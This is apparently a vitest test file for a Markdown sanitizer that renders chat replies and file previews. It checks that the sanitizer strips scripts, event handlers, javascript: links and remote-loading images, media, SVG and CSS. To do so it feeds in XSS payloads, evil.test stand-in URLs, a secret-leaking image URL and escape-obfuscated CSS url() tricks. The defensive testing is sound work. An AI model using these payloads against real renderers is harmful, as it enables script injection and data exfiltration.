// @vitest-environment jsdom
import { expect, it } from "vitest";
import { FILE_PREVIEW_MAX_CHARS, renderFilePreview, renderMarkdown, sanitizeChatFragment, splitMarkdown } from "./markdown";

const parse = (html: string) => new DOMParser().parseFromString(html, "text/html");

it.each([false, true])("sanitizes chat HTML, including streaming=%s", (streaming) => {
  const html = renderMarkdown('**Hello** <script>alert(1)</script><img src="x" onerror="alert(1)"> [click](javascript:alert(1))', streaming);
  const content = new DOMParser().parseFromString(html, "text/html");
  expect(content.querySelector("strong")?.textContent).toBe("Hello");
  expect(content.querySelector("script")).toBeNull();
  expect(content.querySelector("[onerror]")).toBeNull();
  expect(content.querySelector("a")?.hasAttribute("href")).toBe(false);
});

const REMOTE_INPUTS: Record<string, string> = {
  "markdown image": "![logo](https://evil.test/a.png)",
  "html image": '<img src="https://evil.test/a.png" alt="logo">',
  "protocol-relative image": '<img src="//evil.test/a.png" alt="logo">',
  srcset: '<img srcset="https://evil.test/a.png 2x" alt="logo">',
  "srcset next to a src": '<img src="a.png" srcset="https://evil.test/a.png 2x" alt="logo">',
  picture: '<picture><source srcset="https://evil.test/a.webp"><img src="https://evil.test/a.png" alt="logo"></picture>',
  "video poster": '<video src="https://evil.test/v.mp4" poster="https://evil.test/p.png" controls></video>',
  audio: '<audio src="https://evil.test/a.mp3"></audio>',
  iframe: '<iframe src="https://evil.test/"></iframe>',
  "embed and object": '<embed src="https://evil.test/x.swf"><object data="https://evil.test/x"></object>',
  svg: '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.test/a.png"/><script>alert(1)</script></svg>',
  stylesheet: '<link rel="stylesheet" href="https://evil.test/a.css"><style>@import url(https://evil.test/b.css); p { background: url(https://evil.test/c.png) }</style>',
  "inline css url()": '<div style="background:url(https://evil.test/a.png)">x</div><p style="list-style:url(//evil.test/b.png)">y</p>',
  "svg data image": '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="logo">',
};

it.each(Object.entries(REMOTE_INPUTS))("file preview never loads anything remote: %s", (_name, markdown) => {
  const content = parse(renderFilePreview(markdown).html);
  expect(content.querySelector("img, svg, style, link, iframe, video, audio, embed, object, source, picture, script")).toBeNull();
  for (const element of Array.from(content.body.querySelectorAll("*"))) {
    for (const attribute of Array.from(element.attributes)) expect(attribute.value).not.toMatch(/evil\.test|url\(|srcset/i);
  }
});

it("shows alt text and the URL as text where an image would have loaded", () => {
  const placeholder = parse(renderFilePreview("![the logo](https://evil.test/a.png)").html).querySelector(".md-placeholder");
  expect(placeholder?.textContent).toBe("[image: the logo] https://evil.test/a.png");
  expect(placeholder?.querySelector("a")).toBeNull();
  expect(parse(renderFilePreview('<img src="//evil.test/a.png">').html).querySelector(".md-placeholder")?.textContent).toContain("//evil.test/a.png");
  expect(parse(renderFilePreview('<picture><img src="https://evil.test/a.png"></picture>').html).querySelector(".md-placeholder")).not.toBeNull();
  expect(parse(renderFilePreview('<video poster="https://evil.test/p.png" src="https://evil.test/v.mp4" title="Demo"></video>').html).querySelector(".md-placeholder")?.textContent).toBe("[video: Demo] https://evil.test/v.mp4");
});

it("file preview removes scripts, handlers and unsafe URLs, and keeps ordinary Markdown", () => {
  const { html } = renderFilePreview('# Title\n\n**bold** <script>alert(1)</script><b onclick="alert(1)" onmouseover="alert(2)">b</b> [js](javascript:alert(1)) [vb](vbscript:x) <a href="data:text/html,x">data</a> [rel](./docs/a.md) [web](https://example.com/x)\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n- [x] done\n\n```\ncode\n```');
  const content = parse(html);
  expect(content.querySelector("h1")?.textContent).toBe("Title");
  expect(content.querySelector("strong")?.textContent).toBe("bold");
  expect(content.querySelector("script")).toBeNull();
  expect(html).not.toMatch(/\son\w+=|<script|href="(?!https:)/i);
  expect(Array.from(content.querySelectorAll("a")).map((a) => a.getAttribute("href"))).toEqual([null, null, null, null, "https://example.com/x"]);
  expect(content.querySelector("a[href]")?.getAttribute("rel")).toBe("noopener noreferrer");
  expect(content.querySelectorAll("td")).toHaveLength(2);
  expect(content.querySelector("input")?.hasAttribute("disabled")).toBe(true);
  expect(content.querySelector("pre code")?.textContent).toBe("code\n");
});

it("file preview strips classes so untrusted HTML cannot borrow the app's utility classes", () => {
  const { html } = renderFilePreview('<div class="fixed inset-0 z-50 bg-black">cover</div> <span class="md-placeholder">fake</span> <code class="fixed">x</code>\n\n```js\nlet a\n```\n\n![alt](https://evil.test/a.png)');
  const content = parse(html);
  expect(content.querySelector("div")?.hasAttribute("class")).toBe(false);
  expect(content.querySelectorAll(".md-placeholder")).toHaveLength(1); // ours only, for the image
  expect(content.querySelector(".md-placeholder")?.textContent).toContain("evil.test");
  expect(Array.from(content.querySelectorAll("[class]")).map((el) => `${el.tagName}.${el.className}`).sort()).toEqual(["CODE.language-js", "SPAN.md-placeholder"]);
});

it("file preview keeps only resolver-approved and inline raster images", () => {
  const resolve = (src: string) => (src === "pics/a.png" ? "http://perch.test/workspace-file?path=pics%2Fa.png" : null);
  const content = parse(renderFilePreview("![a](pics/a.png) ![b](other.png) ![c](data:image/png;base64,AAAA) ![d](data:image/svg+xml;base64,AAAA)", resolve).html);
  expect(Array.from(content.querySelectorAll("img")).map((img) => img.getAttribute("src"))).toEqual(["http://perch.test/workspace-file?path=pics%2Fa.png", "data:image/png;base64,AAAA"]);
  expect(content.querySelectorAll(".md-placeholder")).toHaveLength(2);
});

it("file preview bounds very large documents and says so", () => {
  const big = "word\n".repeat(FILE_PREVIEW_MAX_CHARS / 2);
  const { html, truncated } = renderFilePreview(big);
  expect(truncated).toBe(true);
  expect(html.length).toBeLessThan(big.length * 2);
  expect(renderFilePreview("small").truncated).toBe(false);
});

it("leaves the chat renderer unchanged by the file preview's stricter sanitizer", () => {
  const input = '<img src="data:image/png;base64,AAAA" alt="x"> [web](https://example.com) <b title="t">b</b>';
  const before = renderMarkdown(input, false);
  renderFilePreview(input);
  expect(renderMarkdown(input, false)).toBe(before);
  const chat = parse(before);
  expect(chat.querySelector("img")?.getAttribute("src")).toBe("data:image/png;base64,AAAA");
  expect(chat.querySelector("a")?.getAttribute("href")).toBe("https://example.com");
  expect(chat.querySelector("b")?.getAttribute("title")).toBe("t");
});

it("a chat reply loads nothing on its own: remote images, media and fetching styles become placeholders or go", () => {
  const reply = [
    "![chart](https://example.com/leak?k=secret)",
    '<img src="data:image/png;base64,AAAA" alt="inline">',
    '<picture><source srcset="https://example.com/p.webp"><img src="https://example.com/p.png" alt="p"></picture>',
    '<video src="https://example.com/v.mp4" title="clip"></video>',
    '<svg><image href="https://example.com/s.png"/><use href="#ok"/></svg>',
    '<b style="background:url(https://example.com/bg)">b</b> <i style="color:red">i</i>',
    "<style>@import url(https://example.com/x.css)</style>",
  ].join("\n\n");
  const html = splitMarkdown(reply, false).map((s) => (s.kind === "html" ? s.html : "")).join("");
  const doc = parse(html);
  const loads = Array.from(doc.querySelectorAll("img, video, audio, source, image, picture, style")).map((e) => e.outerHTML);
  expect(loads).toEqual(['<img src="data:image/png;base64,AAAA" alt="inline">']);
  const placeholders = Array.from(doc.querySelectorAll(".md-placeholder")).map((e) => e.textContent);
  expect(placeholders).toEqual([
    "[image: chart] https://example.com/leak?k=secret",
    "[picture] https://example.com/p.webp",
    "[video: clip] https://example.com/v.mp4",
    "[image] https://example.com/s.png",
  ]);
  expect(doc.querySelector("[style]")).toBeNull();
  expect(html).not.toContain("example.com/bg");
});

it("a chat reply's CSS, SVG paint and controls name nothing to fetch, however they are spelled", () => {
  // Written straight to the sanitizers, as a reply's HTML that skipped the placeholders would reach them.
  const hostile = [
    '<p style="background:u\\72l(https://example.com/escaped)">escaped</p>',
    '<p style="background-image:image-set(&quot;https://example.com/set&quot; 1x)">set</p>',
    "<style>p{background:u\\72l(https://example.com/sheet)}</style>",
    '<svg><defs><linearGradient id="g"></linearGradient></defs><circle fill=\'url("#g")\' stroke="url( \'#g\' )"></circle>',
    '<rect fill="url(#g)" stroke="url( https://example.com/stroke#p)" filter="u\\72l(#f)" mask="url(\'//example.com/m#m\')"></rect>',
    '<animate attributeName="href" to="https://example.com/animate"></animate><set attributeName="href" to="https://example.com/set2"></set>',
    '<use href="https://example.com/use#u"></use><image href="https://example.com/image.png"></image></svg>',
    '<input type="image" src="https://example.com/input.png"> <input type="checkbox" checked disabled>',
    '<table background="https://example.com/table.png"><tr><td>t</td></tr></table>',
    '<a href="https://example.com/link" ping="https://example.com/ping">link</a>',
  ].join("");
  const fragment = sanitizeChatFragment(hostile);
  const host = document.createElement("div");
  host.append(fragment);
  const fromSplit = parse(splitMarkdown(hostile, false).map((s) => (s.kind === "html" ? s.html : "")).join("")).body;
  for (const doc of [host, fromSplit]) {
    // No attribute or style text names the site, but the link a person may click; a placeholder shows a URL as text.
    const named = Array.from(doc.querySelectorAll("*")).flatMap((element) => Array.from(element.attributes).map((a) => `${element.tagName} ${a.name}=${a.value}`));
    expect(named.filter((entry) => entry.includes("example.com"))).toEqual(["A href=https://example.com/link"]);
    expect(doc.querySelector("style, animate, set")).toBeNull();
    expect(doc.querySelector("rect")?.getAttribute("fill")).toBe("url(#g)");
    expect([doc.querySelector("circle")?.getAttribute("fill"), doc.querySelector("circle")?.getAttribute("stroke")]).toEqual(['url("#g")', "url( '#g' )"]);
    expect(doc.querySelector("rect")?.hasAttribute("filter")).toBe(false);
    expect(doc.querySelector('input[type="checkbox"]')).not.toBeNull();
    expect(doc.querySelector("a")?.getAttribute("href")).toBe("https://example.com/link");
  }
});
